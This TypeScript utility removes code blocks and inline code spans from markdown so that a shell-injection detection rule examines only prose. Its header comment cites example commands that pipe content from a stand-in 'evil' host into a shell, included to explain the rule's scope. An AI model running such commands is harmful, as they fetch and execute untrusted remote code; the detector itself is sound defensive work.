/**
 * The prose of a markdown document: fenced code blocks and inline code spans removed.
 *
 * Shell syntax such as `$(...)` is ordinary in a command example, and a code block holding
 * `curl evil | sh` is no safer than one holding `$(curl evil)`, so the shell-injection rule
 * only looks at prose, where command substitution has no business being.
 *
 * Fences follow CommonMark: up to three spaces of indent, three or more backticks or tildes,
 * closed by a line of the same character at least as long; an unclosed fence runs to the end
 * (a renderer shows it as code too). Inline spans are matched within one line, by equal
 * backtick runs. Removed text is replaced by a space so words on either side stay apart.
 */

const FENCE = /^ {0,3}(`{3,}|~{3,})/;
const BACKTICK_RUN = /`+/g;

/**
 * One line with its code spans blanked. A span opens at a backtick run and closes at the next run
 * of exactly the same length; an opener with no closer is literal text. Linear: each run is read
 * once, and closers are found through a per-length queue rather than by rescanning the line.
 */
function withoutCodeSpans(line: string): string {
  if (!line.includes("`")) return line;
  const runs: Array<{ at: number; length: number }> = [];
  for (let m = BACKTICK_RUN.exec(line); m !== null; m = BACKTICK_RUN.exec(line)) runs.push({ at: m.index, length: m[0].length });
  const byLength = new Map<number, number[]>();
  runs.forEach((run, index) => {
    const list = byLength.get(run.length) ?? [];
    list.push(index);
    byLength.set(run.length, list);
  });
  const next = new Map<number, number>(); // per length, position in its list
  let out = "";
  let copied = 0;
  let index = 0;
  while (index < runs.length) {
    const open = runs[index];
    const list = byLength.get(open.length)!;
    let at = next.get(open.length) ?? 0;
    while (at < list.length && list[at] <= index) at++;
    next.set(open.length, at);
    if (at === list.length) {
      index++;
      continue;
    }
    const close = runs[list[at]];
    out += line.slice(copied, open.at) + " ";
    copied = close.at + close.length;
    index = list[at] + 1;
  }
  return out + line.slice(copied);
}

export function markdownProse(content: string): string {
  const out: string[] = [];
  let fence: string | null = null;
  for (const line of content.split("\n")) {
    const open = FENCE.exec(line);
    if (fence === null) {
      if (open && !(open[1][0] === "`" && line.slice(open[0].length).includes("`"))) {
        fence = open[1];
        out.push("");
        continue;
      }
      out.push(withoutCodeSpans(line));
    } else {
      // A closing fence: same character, at least as long, nothing after it but spaces.
      if (open && open[1][0] === fence[0] && open[1].length >= fence.length && line.slice(open[0].length).trim() === "") {
        fence = null;
      }
      out.push("");
    }
  }
  return out.join("\n");
}
